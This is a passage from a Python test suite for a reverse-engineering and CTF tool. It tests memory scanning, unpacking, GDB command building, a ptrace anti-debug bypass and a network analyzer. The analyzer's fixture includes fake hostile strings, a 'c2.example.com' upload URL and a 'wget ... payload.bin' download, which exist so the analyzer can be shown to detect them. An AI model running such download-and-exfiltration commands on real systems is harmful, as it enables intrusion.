        st = sm.upsert_from_spec(
            "Player",
            "i32 hp\nf32 speed\nptr inv\nstr16 name\n",
        )
        self.assertEqual(st.total_size, 4 + 4 + 8 + 16)

        sm2 = StructManager(sm_dir)
        sm2.load()
        st2 = sm2.get("Player")
        self.assertIsNotNone(st2)
        assert st2 is not None

        raw = struct.pack("<ifQ", 250, 3.5, 0x7FFE12340000) + b"Kitsune\x00" + b"\x00" * 8
        rows = sm2.decode_bytes(st2, raw, 0x601000)
        self.assertEqual(len(rows), 4)
        self.assertIn("250", rows[0]["value"])
        self.assertEqual(rows[0]["addr"], "0x601000")
        self.assertEqual(rows[1]["value"], "3.5")
        self.assertEqual(rows[2]["value"], "0x7ffe12340000")
        self.assertEqual(rows[3]["value"], '"Kitsune"')

    def test_mem_scanner_first_and_next_scan_filters(self) -> None:
        import struct
        from other_tools.mem_scanner import MemScanEngine

        eng = MemScanEngine()
        b100 = eng.encode_value("100", "i32")
        self.assertEqual(b100, struct.pack("<i", 100))
        self.assertEqual(eng.decode_value(b100, "i32"), "100")

        # Simula payload JSON di First Scan ricevuto da GDB
        ok, _msg, hits = eng.apply_gdb_scan_payload(
            {
                "ok": True,
                "mode": "first",
                "vtype": "i32",
                "regions": 4,
                "hits": [
                    {"addr": 0x404000, "hex": struct.pack("<i", 100).hex(), "region": "[heap]"},
                    {"addr": 0x404004, "hex": struct.pack("<i", 100).hex(), "region": "[heap]"},
                    {"addr": 0x404008, "hex": struct.pack("<i", 100).hex(), "region": "[stack]"},
                ],
            }
        )
        self.assertTrue(ok)
        self.assertEqual(len(hits), 3)

        # Next Scan: decreased (0x404000 scende a 85, 0x404004 resta 100, 0x404008 sale a 120)
        ok2, _msg2, hits2 = eng.apply_gdb_scan_payload(
            {
                "ok": True,
                "mode": "next",
                "filter": "decreased",
                "val": "",
                "vtype": "i32",
                "reads": {
                    str(0x404000): struct.pack("<i", 85).hex(),
                    str(0x404004): struct.pack("<i", 100).hex(),
                    str(0x404008): struct.pack("<i", 120).hex(),
                },
            }
        )
        self.assertTrue(ok2)
        self.assertEqual([h.address for h in hits2], [0x404000])
        self.assertEqual(hits2[0].value_str, "85")
        self.assertEqual(hits2[0].prev_value_str, "100")

        # Verifica generazione comandi GDB Python JSON-framed
        cmd1 = eng.build_gdb_first_scan_command("42", "i32")
        self.assertIn(eng.MARKER_START, cmd1)
        self.assertIn(eng.MARKER_END, cmd1)
        cmd2 = eng.build_gdb_next_scan_command("exact", "85", "i32")
        self.assertIn(str(0x404000), cmd2)

        # Modalità 'all' (tutti i tipi contemporaneamente: int, float, double, byte, ascii)
        pats_int = eng.expand_all_patterns("100")
        pat_types = [vt for vt, _ in pats_int]
        for expected in ("i32", "i64", "f32", "f64", "u8", "ascii"):
            self.assertIn(expected, pat_types)

        pats_flt = eng.expand_all_patterns("3.5")
        self.assertEqual([vt for vt, _ in pats_flt], ["f32", "f64", "ascii"])

        eng_all = MemScanEngine()
        ok_a, _m_a, hits_a = eng_all.apply_gdb_scan_payload(
            {
                "ok": True,
                "mode": "first",
                "vtype": "all",
                "regions": 2,
                "hits": [
                    {"addr": 0x500000, "hex": struct.pack("<i", 100).hex(), "vtype": "i32", "region": "[heap]"},
                    {"addr": 0x500010, "hex": struct.pack("<f", 100.0).hex(), "vtype": "f32", "region": "[heap]"},
                    {"addr": 0x500020, "hex": struct.pack("<d", 100.0).hex(), "vtype": "f64", "region": "[heap]"},
                ],
            }
        )
        self.assertTrue(ok_a)
        self.assertEqual([h.vtype for h in hits_a], ["i32", "f32", "f64"])

        # Next Scan in modalità 'all' con valore decimale '85.5': solo f32/f64 devono sopravvivere
        ok_n, _m_n, hits_n = eng_all.apply_gdb_scan_payload(
            {
                "ok": True,
                "mode": "next",
                "filter": "exact",
                "val": "85.5",
                "vtype": "all",
                "reads": {
                    str(0x500000): struct.pack("<i", 85).hex(),
                    str(0x500010): struct.pack("<f", 85.5).hex(),
                    str(0x500020): struct.pack("<d", 100.0).hex(),
                },
            }
        )
        self.assertTrue(ok_n)
        self.assertEqual([(h.address, h.vtype, h.value_str) for h in hits_n], [(0x500010, "f32", "85.5")])

        cmd_all = eng_all.build_gdb_first_scan_command("100", "all")
        self.assertIn("f32", cmd_all)
        self.assertIn("i64", cmd_all)

    def test_gdb_mi_parser_and_python_console_runner(self) -> None:
        from gdb_backend.mi_parser import GdbMIParser
        from other_tools.tools_core import execute_kitsune_script

        rec1 = GdbMIParser.parse_line('42^done,value="0x401000",regs=[{name="rax",val="10"}]')
        self.assertEqual(rec1.record_type, "result")
        self.assertEqual(rec1.token, "42")
        self.assertEqual(rec1.cls, "done")
        self.assertEqual(rec1.payload["value"], "0x401000")
        self.assertEqual(rec1.payload["regs"][0]["name"], "rax")

        rec2 = GdbMIParser.parse_line('*stopped,reason="breakpoint-hit",bkptno="1",frame={addr="0x401120",func="main"}')
        self.assertEqual(rec2.record_type, "exec")
        self.assertEqual(rec2.cls, "stopped")
        self.assertEqual(rec2.payload["frame"]["func"], "main")

        rec3 = GdbMIParser.parse_line('~"Hello\\nWorld"')
        self.assertEqual(rec3.record_type, "console")
        self.assertEqual(rec3.payload, "Hello\nWorld")

        frame = GdbMIParser.extract_json_frame(
            ["noise", "===START===", '{"ok": true, "n": 7}', "===END===", "more"],
            "===START===",
            "===END===",
        )
        self.assertEqual(frame, {"ok": True, "n": 7})

        ok, out = execute_kitsune_script("x = a + 5\nprint(f'RES={x}')", {"a": 10})
        self.assertTrue(ok)
        self.assertIn("RES=15", out)

        ok_err, out_err = execute_kitsune_script("1 / 0", {})
        self.assertFalse(ok_err)
        self.assertIn("ZeroDivisionError", out_err)

    def test_data_symbols_discovery_func_ptr_and_synced_rename(self) -> None:
        from static_engine.addr_mapper import ElfSection

        mapper = AddressMapper()
        mapper.binary_format = "pe"
        mapper.sections = [
            ElfSection(".text", 1, 0x401000, 0x400, 0x1000, "AX"),
            ElfSection(".data", 1, 0x404000, 0x1400, 0x1000, "WA"),
        ]
        sp = StaticProgram(binary_path="syn_data", is_pie=False, entry_addr=0x401000, arch="x86_64", is_stripped=True)
        ins1 = InsnRecord(
            0x401000, "0x401000", 6, b"\x00" * 6, "call", "QWORD PTR [rip+0x2ffa]",
            "call QWORD PTR [rip+0x2ffa]", ".text", 0x401000, "call", rip_rel_addr=0x404000, next_addr=0x401006,
        )
        ins2 = InsnRecord(
            0x401006, "0x401006", 6, b"\x00" * 6, "mov", "eax, DWORD PTR [rip+0x2ff8]",
            "mov eax, DWORD PTR [rip+0x2ff8]", ".text", 0x401000, "seq", rip_rel_addr=0x404008, next_addr=None,
        )
        sp.insns_by_addr[ins1.addr] = ins1
        sp.insns_by_addr[ins2.addr] = ins2
        sp.functions_by_addr[0x401000] = FunctionRecord(0x401000, 0x40100C, "sub_401000", ".text", insn_addrs=[0x401000, 0x401006])

        StaticAnalyzer._discover_data_symbols("syn_data", mapper, sp)
        sp.finalize_indices()

        self.assertIn(0x404000, sp.data_symbols_by_addr)
        self.assertIn(0x404008, sp.data_symbols_by_addr)
        self.assertTrue(sp.data_symbols_by_addr[0x404000].is_func_ptr)
        self.assertEqual(sp.data_symbols_by_addr[0x404000].kind, "FUNC_PTR")
        self.assertFalse(sp.data_symbols_by_addr[0x404008].is_func_ptr)

        db = ProjectDB(self.tmp_path / "conf_data_rename", mapper)
        db.static_prog = sp
        self.assertEqual(db.get_symbol_or_label(0x404000), "fptr_404000")
        db.set_label(0x404000, "put_dato_printf")
        self.assertEqual(db.display_data_name("fptr_404000", 0x404000), "put_dato_printf")
        self.assertEqual(db.get_symbol_or_label(0x404000), "put_dato_printf")

    def test_unknown_initial_value_scan_and_pe_extra_regions(self) -> None:
        import struct
        from other_tools.mem_scanner import MemScanEngine

        eng = MemScanEngine()
        pe_regs = [(0x140003000, 0x140004000, "PE:.data")]
        cmd_unk = eng.build_gdb_unknown_scan_command("all", extra_regions=pe_regs)
        self.assertIn("_kitsune_unk_snap", cmd_unk)
        self.assertIn("PE:.data", cmd_unk)

        ok_i, msg_i, hits_i = eng.apply_gdb_scan_payload(
            {"ok": True, "mode": "unknown_init", "vtype": "all", "regions": 2, "total_bytes": 65536}
        )
        self.assertTrue(ok_i)
        self.assertTrue(eng.unknown_active)
        self.assertEqual(hits_i, [])
        self.assertIn("64 KB", msg_i)

        cmd_next = eng.build_gdb_unknown_next_command("decreased", "", "all")
        self.assertIn("unknown_next", cmd_next)

        ok_n, _msg_n, hits_n = eng.apply_gdb_scan_payload(
            {
                "ok": True,
                "mode": "unknown_next",
                "filter": "decreased",
                "vtype": "all",
                "hits": [
                    {
                        "addr": 0x140003020,
                        "hex": struct.pack("<i", 75).hex(),
                        "prev_hex": struct.pack("<i", 100).hex(),
                        "vtype": "i32",
                        "region": "PE:.data",
                    }
                ],
            }
        )
        self.assertTrue(ok_n)
        self.assertFalse(eng.unknown_active)
        self.assertEqual(len(hits_n), 1)
        self.assertEqual((hits_n[0].value_str, hits_n[0].prev_value_str), ("75", "100"))

    def test_data_inspector_report_decodes_value_pointer_and_behavior(self) -> None:
        import struct
        from static_engine.xref_engine import DataAccessRecord
        from other_tools.tools_core import build_data_inspector_report

        sp = StaticProgram(binary_path="syn_di", is_pie=False, entry_addr=0x401000, arch="x86_64", is_stripped=False)
        sp.functions_by_addr[0x401200] = FunctionRecord(0x401200, 0x401240, "secret_printf", ".text")
        sp.finalize_indices()

        raw = struct.pack("<Q", 0x401200) + b"HELLO_VAR\x00" + b"\x00" * 14
        accesses = [
            DataAccessRecord(
                insn_addr=0x401010, func_addr=0x401200, target_addr=0x404000,
                access_kind="WRITE", badge="✏ SCRIVE", detail="Scrive valore",
            ),
            DataAccessRecord(
                insn_addr=0x401020, func_addr=0x401200, target_addr=0x404000,
                access_kind="READ", badge="👁 LEGGE", detail="Legge valore",
            ),
        ]
        rep = build_data_inspector_report(
            raw_bytes=raw,
            static_addr=0x404000,
            runtime_addr=0x404000,
            name="put_dato",
            orig_name="fptr_404000",
            section=".data",
            kind="FUNC_PTR",
            size=8,
            is_func_ptr=True,
            accesses=accesses,
            prog=sp,
            project_db=None,
            source_label="⚡ RAM LIVE (GDB)",
        )
        ptr_rows = [r for r in rep["decoded"] if r[0] == "Pointer (64-bit)"]
        self.assertEqual(len(ptr_rows), 1)
        self.assertIn("secret_printf", ptr_rows[0][2])
        self.assertTrue(any("PUNTATORE A FUNZIONE" in ln for ln in rep["does"]))
        self.assertTrue(any("SCRITTA/MODIFICATA" in ln for ln in rep["does"]))
        self.assertTrue(any("NON è usata direttamente in istruzioni cmp/test" in ln for ln in rep["does_not"]))
        self.assertEqual(len(rep["access_rows"]), 2)

        # Verifica riconoscimento automatico Nodo Albero (val + left* + right*) vs Hash
        tree_raw = struct.pack("<QQQ", 42, 0x404100, 0x404200) + b"\x00" * 40
        rep_tree = build_data_inspector_report(
            raw_bytes=tree_raw,
            static_addr=0x404000,
            runtime_addr=0x404000,
            name="root_node",
            orig_name="DAT_404000",
            section=".data",
            kind="DATA",
            size=24,
            is_func_ptr=False,
            accesses=[],
            prog=sp,
        )
        self.assertIn("Nodo Albero", rep_tree["decoded"][0][1])
        self.assertTrue(any(r[0] == "Pointer (+0x08)" and r[1] == "0x404100" for r in rep_tree["decoded"]))
        self.assertTrue(any(r[0] == "Pointer (+0x10)" and r[1] == "0x404200" for r in rep_tree["decoded"]))

    def test_unpacker_entropy_signatures_and_gdb_dump_command(self) -> None:
        from other_tools.unpacker_engine import UnpackerEngine
        from static_engine.addr_mapper import ElfSection

        self.assertEqual(UnpackerEngine.shannon_entropy(b"\x00" * 256), 0.0)
        self.assertEqual(UnpackerEngine.shannon_entropy(bytes(range(256))), 8.0)

        # Binario fittizio con firma UPX + sezione ad alta entropia
        fake_upx = self.tmp_path / "challenge_upx.bin"
        payload = bytes(range(256)) * 16  # entropia = 8.0
        fake_upx.write_bytes(b"\x7fELF" + b"\x00" * 60 + b"UPX!" + payload)

        mapper = AddressMapper()
        mapper.sections = [
            ElfSection("UPX0", 1, 0x401000, 0, 0x1000, "WAX"),
            ElfSection("UPX1", 1, 0x402000, 68, len(payload), "WAX"),
        ]
        rep = UnpackerEngine.analyze_binary(str(fake_upx), mapper)
        self.assertTrue(rep.is_packed)
        self.assertTrue(rep.has_rwx)
        self.assertIn("UPX", rep.detected_packers)
        self.assertGreaterEqual(rep.max_section_entropy, 7.9)

        # Verifica comandi GDB OEP & Dump RAM JSON-framed (inclusi catch syscall per binari statici/stripped)
        oep_elf = UnpackerEngine.build_gdb_oep_breakpoints_commands(is_pe=False)
        self.assertIn("break mprotect", oep_elf)
        self.assertIn("catch syscall mprotect", oep_elf)
        self.assertIn("catch syscall memfd_create", oep_elf)
        oep_pe = UnpackerEngine.build_gdb_oep_breakpoints_commands(is_pe=True)
        self.assertIn("break VirtualAlloc", oep_pe)
        self.assertIn("break NtProtectVirtualMemory", oep_pe)

        dump_cmd = UnpackerEngine.build_gdb_dump_memory_command("0x402000", 4096, str(self.tmp_path / "out.bin"))
        self.assertIn(UnpackerEngine.MARKER_DUMP_START, dump_cmd)
        self.assertIn(UnpackerEngine.MARKER_DUMP_END, dump_cmd)

        # Verifica selezione sezioni packed + comando rebuild + ricostruzione ELF/PE completo su disco
        regs = UnpackerEngine.select_packed_sections(rep, mapper)
        self.assertEqual([r[0] for r in regs], ["UPX0", "UPX1"])
        out_rebuilt = self.tmp_path / "challenge_unpacked.bin"
        rcmd = UnpackerEngine.build_gdb_rebuild_read_command(regs, str(out_rebuilt))
        self.assertIn(UnpackerEngine.MARKER_REBUILD_START, rcmd)
        self.assertIn(UnpackerEngine.MARKER_REBUILD_END, rcmd)

        decrypted_code = b"\x55\x48\x89\xe5\xb8\x2a\x00\x00\x00\x5d\xc3"
        ok_rb, _msg_rb, tot_w = UnpackerEngine.rebuild_unpacked_binary(
            str(fake_upx),
            str(out_rebuilt),
            [("UPX1", 68, decrypted_code)],
        )
        self.assertTrue(ok_rb)
        self.assertEqual(tot_w, len(decrypted_code))
        rebuilt_bytes = out_rebuilt.read_bytes()
        self.assertEqual(rebuilt_bytes[:4], b"\x7fELF")
        self.assertEqual(rebuilt_bytes[68 : 68 + len(decrypted_code)], decrypted_code)

    def test_ghidra_profiles_and_per_profile_cache(self) -> None:
        from ghidra_backend.decompiler import GHIDRA_EXPORT_SCRIPT, GhidraDecompiler, GhidraProfile, GhidraProfileManager

        self.assertIn("setNoCastPrint", GHIDRA_EXPORT_SCRIPT)
        self.assertIn("setIntegerFormat", GHIDRA_EXPORT_SCRIPT)
        self.assertIn("setEliminateUnreachable", GHIDRA_EXPORT_SCRIPT)

        conf_dir = self.tmp_path / "conf_gprof"
        mgr = GhidraProfileManager(conf_dir)
        clean = mgr.get("clean_ctf")
        self.assertTrue(clean.no_cast_printing)
        self.assertIn("nocast=1", clean.to_cli_flags())

        custom = GhidraProfile(
            profile_id="my_ctf",
            name="My CTF Profile",
            description="Test custom",
            no_cast_printing=True,
            warn_unreachable=True,
            func_timeout_sec=30,
            builtin=False,
        )
        mgr.upsert(custom)

        mgr2 = GhidraProfileManager(conf_dir)
        mgr2.load()
        loaded = mgr2.get("my_ctf")
        self.assertEqual(loaded.name, "My CTF Profile")
        self.assertTrue(loaded.warn_unreachable)
        self.assertEqual(loaded.func_timeout_sec, 30)

        # Cache separata per profilo
        dummy_bin = self.tmp_path / "dummy_prof.bin"
        dummy_bin.write_bytes(b"\x7fELF" + b"\x90" * 64)
        GhidraDecompiler.save_cache(str(dummy_bin), conf_dir, [{"name": "clean_fn"}], profile_id="clean_ctf")
        GhidraDecompiler.save_cache(str(dummy_bin), conf_dir, [{"name": "audit_fn"}], profile_id="audit_detailed")
        self.assertEqual(
            GhidraDecompiler.load_cached(str(dummy_bin), conf_dir, profile_id="clean_ctf")[0]["name"],
            "clean_fn",
        )
        self.assertEqual(
            GhidraDecompiler.load_cached(str(dummy_bin), conf_dir, profile_id="audit_detailed")[0]["name"],
            "audit_fn",
        )

    def test_gef_engine_patterns_syscalls_and_gdb_commands(self) -> None:
        from other_tools.gef_engine import GefEngine

        pat = GefEngine.pattern_create(128)
        self.assertEqual(len(pat), 128)
        self.assertEqual(GefEngine.pattern_offset(pat[40:48]), 40)
        # Test ricerca offset da intero esadecimale little-endian (tipico di crash RIP/EIP)
        import struct
        le_hex = hex(struct.unpack("<I", pat[32:36].encode("ascii"))[0])
        self.assertEqual(GefEngine.pattern_offset(le_hex), 32)

        # Syscall search Linux x86-64
        sc_exec = GefEngine.search_syscalls_x64("execve")
        self.assertTrue(any(num == 59 and name == "execve" for num, name, _ in sc_exec))
        sc_10 = GefEngine.search_syscalls_x64("10")
        self.assertEqual(sc_10[0][1], "mprotect")

        # Verifica comandi GDB JSON-framed
        for cmd in (
            GefEngine.build_gdb_telescope_command("$rsp", count=8, depth=4),
            GefEngine.build_gdb_canary_command(),
            GefEngine.build_gdb_got_command([("puts", 0x404018)]),
            GefEngine.build_gdb_heap_command(),
        ):
            self.assertIn(GefEngine.MARKER_START, cmd)
            self.assertIn(GefEngine.MARKER_END, cmd)

        # Verifica Bypass ptrace e Smart Decode CTF (Base64 + Hex + XOR brute-force)
        bp_cmds = GefEngine.build_gdb_bypass_ptrace_commands()
        self.assertIn("catch syscall ptrace", bp_cmds)
        dec_b64 = GefEngine.smart_decode("aGlme3Rlc3R9")
        self.assertIn("hif{test}", dec_b64)
        xor_hex = bytes(b ^ 0x5A for b in b"hif{xor_ok}").hex()
        dec_xor = GefEngine.smart_decode(xor_hex)
        self.assertIn("hif{xor_ok}", dec_xor)
        self.assertIn("0x5a", dec_xor)

    def test_errors_catalog_missing_libs_and_classifier(self) -> None:
        from errors import (
            ERROR_CATALOG,
            build_lib_search_dirs,
            classify_gdb_error_line,
            get_error_info,
            parse_ldd_missing,
        )

        self.assertIn("MISSING_SHARED_LIB", ERROR_CATALOG)
        info = get_error_info("MISSING_SHARED_LIB")
        self.assertEqual(info.severity, "WARNING")

        ldd_sample = (
            "\tlinux-vdso.so.1 (0x00007fff12340000)\n"
            "\tlibsecret_ctf.so => not found\n"
            "\tlibcrypto_custom.so.3 => not found\n"
            "\tlibc.so.6 => /lib64/libc.so.6 (0x00007f0000000000)\n"
        )
        self.assertEqual(parse_ldd_missing(ldd_sample), ["libsecret_ctf.so", "libcrypto_custom.so.3"])

        # Estrazione cartelle deduplicate per LD_LIBRARY_PATH
        d1 = self.tmp_path / "libs_a"
        d2 = self.tmp_path / "libs_b"
        d1.mkdir()
        d2.mkdir()
        f1 = d1 / "libsecret_ctf.so"
        f2 = d1 / "libhelper.so"
        f3 = d2 / "libcrypto_custom.so.3"
        for f in (f1, f2, f3):
            f.write_bytes(b"\x7fELF")
        dirs = build_lib_search_dirs([str(f1), str(f2), str(f3)])
        self.assertEqual(dirs, [str(d1.resolve()), str(d2.resolve())])

        # Classificatore errori runtime GDB
        cls_lib = classify_gdb_error_line(
            "./chall: error while loading shared libraries: libsecret_ctf.so: cannot open shared object file"
        )
        self.assertEqual(cls_lib, ("MISSING_SHARED_LIB", "libsecret_ctf.so"))
        cls_perm = classify_gdb_error_line("Cannot exec ./chall: Permission denied.")
        self.assertIsNotNone(cls_perm)
        assert cls_perm is not None
        self.assertEqual(cls_perm[0], "PERMISSION_DENIED")

        # Verifica copertura 360°: >= 25 codici + segnali + anti-debug + classificatore Console Python
        from errors import classify_binary_load_error, classify_python_script_error, format_error_report

        self.assertGreaterEqual(len(ERROR_CATALOG), 25)
        self.assertEqual(classify_gdb_error_line("Program received signal SIGSEGV, Segmentation fault.")[0], "SIGNAL_SIGSEGV")
        self.assertEqual(classify_gdb_error_line("ptrace: Operation not permitted.")[0], "PTRACE_DENIED")
        self.assertEqual(classify_gdb_error_line("Cannot access memory at address 0x0")[0], "MEM_ACCESS_DENIED")
        self.assertEqual(classify_gdb_error_line("There are not enough available hardware resources for this watchpoint")[0], "HW_WATCHPOINT_LIMIT")

        self.assertEqual(classify_python_script_error("SyntaxError: invalid syntax")[0], "SCRIPT_SYNTAX_ERROR")
        self.assertEqual(classify_python_script_error("AttributeError: 'NoneType' object has no attribute 'sorted_functions'")[0], "SCRIPT_NO_BINARY_LOADED")
        self.assertEqual(classify_python_script_error("NameError: name 'foo' is not defined")[0], "SCRIPT_UNKNOWN_SYMBOL")
        self.assertEqual(classify_python_script_error("ZeroDivisionError: division by zero")[0], "SCRIPT_RUNTIME_ERROR")

        sh_file = self.tmp_path / "script.sh"
        sh_file.write_text("#!/bin/sh\necho hi\n", encoding="utf-8")
        self.assertEqual(classify_binary_load_error(str(sh_file))[0], "TEXT_OR_SCRIPT_FILE")
        self.assertIn("Soluzione:", format_error_report("SCRIPT_NO_BINARY_LOADED"))

    def test_live_audit_regressions_offline_scan_snippets_mi_got(self):
        from errors import ERROR_CATALOG
        from gdb_backend.mi_parser import GdbMIParser
        from other_tools.mem_scanner import MemScanEngine
        from static_engine.cfg_engine import CfgBuilder
        from static_engine.cpp_struct_engine import CppDemangler, StructManager
        from static_engine.hex_engine import HexInspector
        from static_engine.xref_engine import XrefEngine
        from other_tools.tools_core import PYTHON_CONSOLE_SNIPPETS, build_data_inspector_report, execute_kitsune_script

        # 1. Catalogo errori aggiornato con i 5 nuovi codici operativi utente (35 totali)
        self.assertGreaterEqual(len(ERROR_CATALOG), 35)
        for code in ("GDB_INFERIOR_BUSY", "SCAN_INVALID_VALUE", "UNPACK_BEFORE_DECRYPT", "WATCHPOINT_NEEDS_GDB", "GHIDRA_SCRIPT_COMPILE_ERR"):
            self.assertIn(code, ERROR_CATALOG)

        # 2. GdbMIParser.extract_json_frame tollera i prompt '(gdb) >>>>>>' emessi da blocchi python..end reali
        frame = GdbMIParser.extract_json_frame(
            [
                "(gdb) >>>>>>>>>>>>>>>>>>>>>>>===GUI_GEF_JSON===\n",
                '{"ok": true, "lines": ["ok"]}\n',
                "===GUI_GEF_END===\n",
            ],
            "===GUI_GEF_JSON===",
            "===GUI_GEF_END===",
        )
        self.assertEqual(frame, {"ok": True, "lines": ["ok"]})

        # 3. Data Inspector classifica .got / .got.plt / GOT come Tabella GOT/IAT (NON Albero!)
        got_raw = b"".join((0x402fe0 + i * 8).to_bytes(8, "little") for i in range(8))
        rep_got = build_data_inspector_report(
            raw_bytes=got_raw,
            static_addr=0x402fd8,
            runtime_addr=0x402fd8,
            name="ptr___libc_start_main",
            orig_name="ptr___libc_start_main",
            section=".got",
            kind="GOT",
            size=8,
            is_func_ptr=True,
            accesses=[],
        )
        struct_row = rep_got["decoded"][0]
        self.assertEqual(struct_row[0], "🧩 Struttura Rilevata")
        self.assertIn("Tabella GOT / IAT", struct_row[1])
        self.assertNotIn("Albero", struct_row[1])

        # 4. Offline RAM Scanner (scan_offline + unknown_scan_offline) + TUTTI gli snippet Console Python su ELF reale
        demo_bin = Path(__file__).resolve().parent.parent / "examples" / "demo_packed_ctf"
        if demo_bin.is_file():
            mapper = AddressMapper()
            mapper.load_binary(str(demo_bin))
            db = ProjectDB(self.tmp_path / "audit_db", mapper)
            prog = StaticAnalyzer.build_static_program(str(demo_bin), mapper)
            xrefs = XrefEngine()
            xrefs.build(prog)

            scanner = MemScanEngine()
            hits = scanner.scan_offline(mapper, db, "Kitsune", "ascii", is_next=False)
            self.assertGreaterEqual(len(hits), 1)
            unk_bytes = scanner.unknown_scan_offline(mapper, db, "i32")
            self.assertGreater(unk_bytes, 0)

            main_fn = next((f for f in prog.sorted_functions if f.orig_name == "main"), prog.sorted_functions[0])
            cfg = CfgBuilder.build_for_function(main_fn.start_addr, prog, db)
            self.assertIsNotNone(cfg)

            sm = StructManager(self.tmp_path / "audit_structs")
            ns = {
                "prog": prog,
                "xrefs": xrefs,
                "mapper": mapper,
                "db": db,
                "hex_eng": HexInspector,
                "cfg": cfg,
                "demangle": CppDemangler.demangle,
                "structs": sm,
                "scan": scanner,
            }
            for sname, scode in PYTHON_CONSOLE_SNIPPETS.items():
                ok, out = execute_kitsune_script(scode, dict(ns))
                self.assertTrue(ok, f"Snippet fallito '{sname}': {out}")

    def test_extreme_audit_regressions_patcher_structs_watchpoints_scanner_timeout_i18n(self) -> None:
        from other_tools.i18n import TRANSLATIONS
        from other_tools.mem_scanner import MemScanEngine
        from static_engine.asm_patcher import AsmPatcher
        from static_engine.cpp_struct_engine import StructManager
        from static_engine.project_db import WatchpointEntry
        from other_tools.tools_core import execute_kitsune_script

        # 1. AsmPatcher must reject unresolved symbols, out-of-range jumps, and silent 32-bit truncation
        for bad_insn in (
            "jmp nonexistent_symbol",
            "call nonexistent_symbol",
            "jmp 0x9999999999999999",
            "mov eax, 0x123456789abcdef",
        ):
            ok, res = AsmPatcher.assemble(bad_insn, 0x401000)
            self.assertFalse(ok, f"AsmPatcher doveva rifiutare {bad_insn!r}, ma ha restituito {res!r}")

        # 2. StructManager must reject negative offsets, oversized structs (>64KB), and duplicate field names
        sm = StructManager(self.tmp_path / "strict_structs")
        for bad_spec in ("-0x10 i32 neg", "0xffffffff i32 huge", "i32 a\ni32 a"):
            with self.assertRaises(ValueError):
                sm.upsert_from_spec("BadStruct", bad_spec)

        # 3. WatchpointEntry C precedence & empty expression safety
        wp_arith = WatchpointEntry(expr="0x401000 + 4", mode="write", size=4)
        self.assertEqual(wp_arith.to_gdb_command(None), "watch *(unsigned int *)(0x401000 + 4)")
        wp_empty = WatchpointEntry(expr="   ", mode="write", size=4)
        self.assertEqual(wp_empty.to_gdb_command(None), "")

        # 4. MemScanEngine.encode_value raises ValueError on range overflow & non-finite floats
        for bad_val, vt in (("-1", "u32"), ("-1", "u64"), ("256", "u8"), ("9999999999999", "i32"), ("NaN", "f32"), ("inf", "f64")):
            with self.assertRaises(ValueError):
                MemScanEngine.encode_value(bad_val, vt)

        # 5. Python Console timeout stops infinite loops without freezing the UI thread
        ok_inf, out_inf = execute_kitsune_script("while True:\n    pass\n", {}, timeout_sec=0.15)
        self.assertFalse(ok_inf)
        self.assertIn("TimeoutError", out_inf)

        # 6. 100% i18n key parity across all 20 languages
        en_keys = set(TRANSLATIONS["en"].keys())
        self.assertEqual(len(TRANSLATIONS), 20)
        for lang, tbl in TRANSLATIONS.items():
            self.assertEqual(set(tbl.keys()), en_keys, f"Chiavi i18n mancanti in '{lang}'")

        # 7. Bidirectional Ghidra C <-> Disassembly/GDB exact line mapping helpers
        fake_fn = {
            "name": "check_license",
            "lines": [
                {"t": "int check_license(int x) {", "a": []},
                {"t": "    if (x == 0x42) {", "a": ["0x1140", "0x1144"]},
                {"t": "        return 1;", "a": ["0x1149"]},
                {"t": "    }", "a": []},
                {"t": "    return 0;", "a": ["0x1150"]},
            ],
        }
        self.assertEqual(GhidraMixin.find_c_line_for_addr(fake_fn, 0x1144), 2)
        self.assertEqual(GhidraMixin.find_c_line_for_addr(fake_fn, 0x1149), 3)
        self.assertEqual(GhidraMixin.find_c_line_for_addr(fake_fn, 0x1150), 5)
        self.assertEqual(GhidraMixin.find_addrs_for_c_lines(fake_fn, 2, 3), [0x1140, 0x1144, 0x1149])
        # Brace-only line (line 4) falls back to nearest mapped line (line 5 -> 0x1150)
        self.assertEqual(GhidraMixin.find_addrs_for_c_lines(fake_fn, 4, 4), [0x1150])

    def test_network_and_globals_analyzer_ping_download_upload(self):
        from types import SimpleNamespace
        from other_tools.net_analyzer import NetworkGlobalsAnalyzer

        # 1. Variabili globali su binario reale demo_var_tracker
        demo_bin = Path(__file__).resolve().parent.parent / "examples" / "demo_var_tracker"
        if demo_bin.is_file():
            m = AddressMapper()
            m.load_binary(str(demo_bin))
            prog = StaticAnalyzer.build_static_program(str(demo_bin), m)
            xr = XrefEngine()
            xr.build(prog)
            globs = NetworkGlobalsAnalyzer.analyze_globals(prog, xr)
            self.assertGreaterEqual(len(globs), 3)
            names = [g.name for g in globs]
            self.assertTrue(any("player_hp" in n or "gold_coins" in n for n in names))
            self.assertTrue(all(g.total_refs > 0 or g.is_func_ptr for g in globs))

        # 2. Classificazione operazioni di rete (PING, DOWNLOAD, UPLOAD, SOCKET, SERVER, TLS, TARGET)
        fake_prog = SimpleNamespace(
            imports_list=[
                SimpleNamespace(name="socket@plt", plt_addr=0x401020, got_addr=0x403010),
                SimpleNamespace(name="connect@plt", plt_addr=0x401030, got_addr=0x403018),
                SimpleNamespace(name="send@plt", plt_addr=0x401040, got_addr=0x403020),
                SimpleNamespace(name="recv@plt", plt_addr=0x401050, got_addr=0x403028),
                SimpleNamespace(name="bind@plt", plt_addr=0x401060, got_addr=0x403030),
                SimpleNamespace(name="SSL_connect@plt", plt_addr=0x401070, got_addr=0x403038),
            ],
            strings_list=[
                SimpleNamespace(value="ping -c 1 10.10.10.5", vaddr=0x402000),
                SimpleNamespace(value="https://c2.example.com/api/upload", vaddr=0x402020),
                SimpleNamespace(value="POST /upload HTTP/1.1", vaddr=0x402050),
                SimpleNamespace(value="wget http://192.168.1.99:8080/payload.bin", vaddr=0x402080),
            ],
            functions_by_addr={},
            insns_by_addr={},
        )
        rep = NetworkGlobalsAnalyzer.analyze_network(fake_prog, xref_engine=None)
        self.assertTrue(rep.has_network)
        for expected_cat in ("PING", "DOWNLOAD", "UPLOAD", "SOCKET", "SERVER", "TLS", "TARGET"):
            self.assertIn(expected_cat, rep.categories_found, f"Missing network category {expected_cat}")
        self.assertTrue(any("10.10.10.5" in t for t in rep.targets))
        self.assertTrue(any("https://c2.example.com/api/upload" in t for t in rep.targets))

        # 3. Comandi breakpoint GDB rete
        cmds_elf = NetworkGlobalsAnalyzer.build_gdb_net_breakpoints_commands(is_pe=False)
        self.assertIn("break connect", cmds_elf)
        self.assertIn("break send", cmds_elf)
        self.assertIn("break recv", cmds_elf)
        cmds_pe = NetworkGlobalsAnalyzer.build_gdb_net_breakpoints_commands(is_pe=True)
